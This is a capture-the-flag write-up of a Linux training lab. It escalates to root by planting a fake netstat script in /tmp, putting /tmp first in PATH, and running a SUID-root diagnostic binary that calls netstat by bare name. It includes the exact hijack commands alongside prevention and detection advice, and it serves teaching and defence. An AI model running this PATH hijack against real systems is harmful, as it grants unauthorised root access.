# Linux Intermediate — Level 33: SUID Subshell & PATH Hijack

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-05
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal, watch look-alike chars)

## Objective
A root-owned **SUID** binary `/usr/local/bin/system_diag` runs a helper command (`netstat`) by its **bare name** instead of an absolute path. Plant a malicious `netstat` earlier in `$PATH`, run the SUID tool, and it executes your payload **as root** — reading `/root/diag_flag.txt`.

## Key concepts
- **SUID (Set User ID):** the `s` bit (`-rwsr-xr-x`) makes a program run as its **owner (root)**, regardless of who launches it. Whatever it does, it does as root.
- **PATH hijacking (T1574.007):** `$PATH` is an ordered list of directories searched for bare command names — **first match wins**. A SUID program that calls `netstat` (not `/bin/netstat`) will run *any* `netstat` found earlier in `$PATH`.
- **The fix a secure program would use:** call helpers by absolute path (`/bin/netstat`) and sanitise `$PATH` — then the hijack is impossible.

## The vulnerable call (from `strings`)
```
netstat -n 2>/dev/null || true
```
Bare `netstat` → searched through `$PATH` → hijackable.

## Trail
```
ls -l /usr/local/bin/system_diag ──▶ -rwsr-xr-x root root  (SUID confirmed)
   │
strings system_diag ──▶ "netstat -n 2>/dev/null || true"  (calls netstat by bare name)
   │
   ├─ wrong turn 1: guessed the helper was `ps` ──▶ real /bin/netstat ran, printed the real
   │                 connection table, no flag (the fake /tmp/ps was never called)
   ├─ wrong turn 2: payload typo `ncat` (netcat) instead of `cat` (file reader)
   │
plant /tmp/netstat = "cat /root/diag_flag.txt"  + chmod +x
export PATH=/tmp:$PATH            (put /tmp first so the fake wins)
   │
/usr/local/bin/system_diag ──▶ root executes YOUR /tmp/netstat ──▶ CTF{REDACTED} 🎯
```

## Commands and their purpose

| Command | Purpose |
|---|---|
| `ls -l /usr/local/bin/system_diag` | Confirm the **SUID bit** (`-rwsr-xr-x`) and owner **root** |
| `strings /usr/local/bin/system_diag \| grep -iE 'netstat\|ss\|ifconfig\|ps\|id'` | Identify the bare-name helper it calls → `netstat -n 2>/dev/null \|\| true` |
| `printf '#!/bin/bash\ncat /root/diag_flag.txt\n' > /tmp/netstat` | Fake `netstat` that cats the flag |
| `chmod +x /tmp/netstat` | Make the fake executable |
| `export PATH=/tmp:$PATH` | Prepend `/tmp` so the fake is found before `/bin/netstat` |
| `/usr/local/bin/system_diag` | SUID-root tool calls `netstat` → runs the fake **as root** → flag |

## The payload
```bash
printf '#!/bin/bash\ncat /root/diag_flag.txt\n' > /tmp/netstat
chmod +x /tmp/netstat
export PATH=/tmp:$PATH
/usr/local/bin/system_diag
```
Result:
```
[*] Running network diagnostic subsystem...
CTF{REDACTED}
[*] Diagnostic check completed successfully.
```

## Evidence
![strings confirms bare netstat call + fake /tmp/netstat + flag printed by system_diag](screenshots/linux-intermediate-level-33-flag.png)

## Mistakes made (and lessons)
- **Guessed the helper name** (`ps`) instead of reading the tool's output first. The clue was already on screen: `system_diag` printed `netstat`'s connection table ("Active Internet connections", "Active UNIX domain sockets"). **Let the program tell you which command it runs** — then shadow *that* name. `strings | grep` nails it definitively.
- **Typo `ncat` vs `cat`** — `ncat` is netcat; it would never print the file. Small typo, zero flag. Re-read the payload before running.
- The fake file name must match the called command **exactly**, and the directory holding it must be **first** in `$PATH`.

## Takeaways
- **Why it works:** a SUID binary that runs helpers by bare name trusts `$PATH`, which the *caller* controls. Control the input to a root process and you control the root process.
- **Security angle (blue team / detection):**
  - **Prevention:** SUID programs must call helpers by absolute path and reset `$PATH` (`PATH=/usr/bin:/bin`); better yet, avoid `system()`/subshells entirely. Audit SUID inventory: `find / -perm -4000 -type f 2>/dev/null`.
  - **Detection:** a SUID-root process spawning a child from a world-writable dir (`/tmp`), or an unusual `execve` of `/tmp/<coreutil-name>`, is a strong privesc signal (Sysmon/`auditd` on `execve` with `euid=0` and a `/tmp` path). Monitor writes of executable files named after system binaries into `$PATH` dirs.
  - MITRE: **T1574.007** (Hijack Execution Flow: Path Interception by PATH Environment Variable) + **T1548.001** (Abuse Elevation Control Mechanism: Setuid/Setgid).
